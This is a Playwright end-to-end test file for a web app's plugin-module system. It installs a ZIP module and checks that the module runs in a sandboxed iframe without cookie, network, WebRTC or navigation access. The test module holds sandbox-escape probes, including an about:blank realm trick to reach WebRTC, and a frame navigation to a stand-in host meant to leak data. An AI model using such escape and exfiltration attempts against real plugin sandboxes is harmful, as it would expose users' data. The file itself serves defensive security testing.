import { strToU8, zipSync } from 'fflate';
import { expect, test, type Page } from './pw';
import seed from '../dev/seed.example.json' with { type: 'json' };

/**
 * 2.36 C: an installed module in the real browser – the admin installs a ZIP and shares it, the pill shows it, its page
 * runs in the sandboxed frame (SDK, theme, storage over the port), it cannot reach the network or the app's cookies,
 * it may change only its own sub-address, and it is gone for users it is not shared with.
 */
const admin = seed.admin;
const CSRF = { 'X-Requested-With': 'vault' };
/** The current upload of the module (a confirmation is bound to it, S-237). */
const revisionOf = async (r: import('@playwright/test').APIRequestContext) => ((await (await r.get('/api/v1/admin/modules')).json()).modules.find((m: { id: string }) => m.id === ID)?.revision as string);
const ID = 'e2e-dash';
test.describe.configure({ mode: 'serial' });

const PAGE = `<!doctype html><html><head><meta charset="utf-8"><title>E2E</title>
<link rel="stylesheet" href="style.css"><script src="/api/v1/module-sdk/v1.js"></script></head>
<body><h1 id="title">E2E-Dashboard</h1><pre id="out">…</pre><button id="sub">Unterseite</button><p id="route"></p>
<script type="module" src="main.mjs"></script></body></html>`;

const MAIN = `import { label } from './dep.mjs';
const out = document.getElementById('out');
const r = { label };
r.cookie = (() => { try { return document.cookie; } catch (e) { return 'throws'; } })();
try { localStorage.setItem('a', '1'); r.ls = localStorage.getItem('a'); } catch (e) { r.ls = 'throws'; }
r.rtc = typeof window.RTCPeerConnection;
// A fresh realm: an iframe without src gets about:blank without a navigation (frame-src does not stop it).
r.blank = (() => { try { const f = document.createElement('iframe'); document.body.append(f); const w = window[0] || f.contentWindow; const C = w.RTCPeerConnection; if (!C) return 'none'; try { new C(); return 'works'; } catch (e) { return 'blocked:' + e.name; } } catch (e) { return 'throws:' + e.message; } })();
try { await fetch('/api/v1/auth/me'); r.fetch = 'ok'; } catch (e) { r.fetch = 'blocked'; }
const init = await vault.ready();
r.module = init.module.id;
r.accent = getComputedStyle(document.documentElement).getPropertyValue('--accent').trim() !== '';
r.vaults = (await vault.vaults.list()).length >= 0;
const n = ((await vault.storage.get('count')) || 0) + 1;
await vault.storage.set('count', n);
r.count = n;
try { await vault.notes.read('x', 'a.md'); r.notes = 'ok'; } catch (e) { r.notes = e.code; }
out.textContent = JSON.stringify(r);
out.dataset.done = '1';
document.getElementById('sub').addEventListener('click', () => vault.navigate('list/2'));
vault.onRoute((p) => { document.getElementById('route').textContent = 'route:' + p; });
`;

function moduleZip(version = '1.0.0'): Buffer {
  const manifest = { id: ID, version, apiVersion: 1, name: 'E2E-Dashboard', icon: 'layout-dashboard', nav: { order: 30 }, permissions: ['vaults:read'], frontend: 'index.html' };
  return Buffer.from(
    zipSync({
      'module.json': strToU8(JSON.stringify(manifest)),
      'index.html': strToU8(PAGE),
      'style.css': strToU8('h1 { color: var(--accent); font-family: var(--font-ui); }'),
      'main.mjs': strToU8(MAIN),
      'dep.mjs': strToU8("export const label = 'dep-ok';"),
    }),
  );
}

async function signIn(p: Page) {
  await p.goto('/');
  await p.getByLabel('Benutzername').fill(admin.username);
  await p.getByLabel('Passwort').fill(admin.password);
  await p.getByRole('button', { name: 'Anmelden' }).click();
  await expect(p.getByTestId('app-topbar')).toBeVisible();
}

test.beforeAll(async ({ request }) => {
  const info = await (await request.get('/api/v1/info')).json();
  if (info.setupRequired) await request.post('/api/v1/setup', { headers: CSRF, data: { username: admin.username, password: admin.password } });
});

test('an installed and shared module shows in the pill and runs sandboxed in its frame', async ({ page: p }) => {
  const errors: string[] = [];
  p.on('pageerror', (e) => errors.push(String(e)));
  await signIn(p);
  const inst = await p.request.post('/api/v1/admin/modules', { headers: { ...CSRF, 'Content-Type': 'application/octet-stream' }, data: moduleZip() });
  expect(inst.status()).toBe(200);
  expect((await inst.json()).module.pending).toBe(true);
  // Not yet confirmed: nobody sees it.
  await p.reload();
  await expect(p.getByTestId('app-topbar')).toBeVisible();
  await expect(p.locator(`[data-module="${ID}"]`)).toHaveCount(0);
  expect((await p.request.patch(`/api/v1/admin/modules/${ID}`, { headers: CSRF, data: { confirm: true, revision: await revisionOf(p.request), enabled: true, access: 'all' } })).status()).toBe(200);
  await p.reload();
  const pill = p.locator(`[data-module="${ID}"]`);
  await expect(pill).toBeVisible();
  await pill.click();
  await expect(p).toHaveURL(new RegExp(`#/m/${ID}$`));
  await expect(pill).toHaveClass(/active/);
  const frame = p.frameLocator('iframe.module-frame');
  await expect(frame.locator('#out')).toHaveAttribute('data-done', '1');
  const r = JSON.parse((await frame.locator('#out').textContent()) ?? '{}');
  expect(r).toMatchObject({ label: 'dep-ok', cookie: 'throws', ls: '1', rtc: 'undefined', fetch: 'blocked', module: ID, accent: true, vaults: true, count: 1, notes: 'module_permission' });
  // An iframe without src (about:blank, no navigation) is a foreign origin to the sandboxed page: no fresh realm with
  // WebRTC behind the shim's back (security check 2.36, Chrome).
  expect(r.blank).toMatch(/^throws:.*cross-origin/);
  await expect(p.locator('iframe.module-frame')).toHaveAttribute('sandbox', 'allow-scripts');
  // Storage lives at the server: a reload counts on.
  await p.reload();
  await expect(frame.locator('#out')).toHaveAttribute('data-done', '1');
  expect(JSON.parse((await frame.locator('#out').textContent()) ?? '{}').count).toBe(2);
  // Its own sub-address only.
  await frame.locator('#sub').click();
  await expect(p).toHaveURL(new RegExp(`#/m/${ID}/list/2$`));
  await expect(frame.locator('#route')).toHaveText('route:list/2');
  // C-10: the frame reloads itself – it greets again and gets a new port; calls go on working.
  const cf = await (await p.locator('iframe.module-frame').elementHandle())!.contentFrame();
  await cf!.evaluate(() => location.reload());
  await expect(frame.locator('#out')).toHaveAttribute('data-done', '1');
  expect(JSON.parse((await frame.locator('#out').textContent()) ?? '{}').count).toBe(3);
  // C-05: whatever changes the theme on <html> reaches the module.
  const now = await p.evaluate(() => document.documentElement.dataset.colorScheme);
  const other = now === 'light' ? 'dark' : 'light';
  await p.evaluate((v) => document.documentElement.setAttribute('data-color-scheme', v), other);
  await expect(frame.locator('html')).toHaveAttribute('data-color-scheme', other);
  expect(errors).toEqual([]);
});

test('an update loads the new version; taking the module away leads home', async ({ page: p }) => {
  await signIn(p);
  await p.goto(`/#/m/${ID}`);
  const frame = p.frameLocator('iframe.module-frame');
  await expect(frame.locator('#out')).toHaveAttribute('data-done', '1');
  const before = await p.locator('iframe.module-frame').getAttribute('src');
  expect((await p.request.post('/api/v1/admin/modules', { headers: { ...CSRF, 'Content-Type': 'application/octet-stream' }, data: moduleZip('1.0.1') })).status()).toBe(200);
  await p.reload();
  await expect(frame.locator('#out')).toHaveAttribute('data-done', '1');
  expect(await p.locator('iframe.module-frame').getAttribute('src')).not.toBe(before);
  // Shared with nobody: the page says so and goes home; the pill entry is gone.
  expect((await p.request.patch(`/api/v1/admin/modules/${ID}`, { headers: CSRF, data: { access: 'none' } })).status()).toBe(200);
  await p.reload();
  await expect(p).toHaveURL(/#\/?$|#\/home/);
  await expect(p.locator(`[data-module="${ID}"]`)).toHaveCount(0);
});

test('a module cannot leave its frame for another site', async ({ page: p }) => {
  await signIn(p);
  expect((await p.request.patch(`/api/v1/admin/modules/${ID}`, { headers: CSRF, data: { access: 'all' } })).status()).toBe(200);
  await p.goto(`/#/m/${ID}`);
  const el = p.locator('iframe.module-frame');
  await expect(p.frameLocator('iframe.module-frame').locator('#out')).toHaveAttribute('data-done', '1');
  const requests: string[] = [];
  p.on('request', (r) => requests.push(r.url()));
  // The page navigates its own frame away (what a module could try to carry data out with).
  const f = await el.elementHandle();
  const cf = await f!.contentFrame();
  await cf!.evaluate(() => {
    location.href = 'https://example.invalid/?leak=1';
  }).catch(() => undefined);
  await p.waitForTimeout(800);
  expect(requests.some((u) => u.startsWith('https://example.invalid'))).toBe(false);
});

test.afterAll(async ({ request }) => {
  const login = await request.post('/api/v1/auth/login', { headers: CSRF, data: { username: admin.username, password: admin.password } });
  const token = (await login.json()).token;
  await request.delete(`/api/v1/admin/modules/${ID}`, { headers: { ...CSRF, Authorization: `Bearer ${token}` } });
});
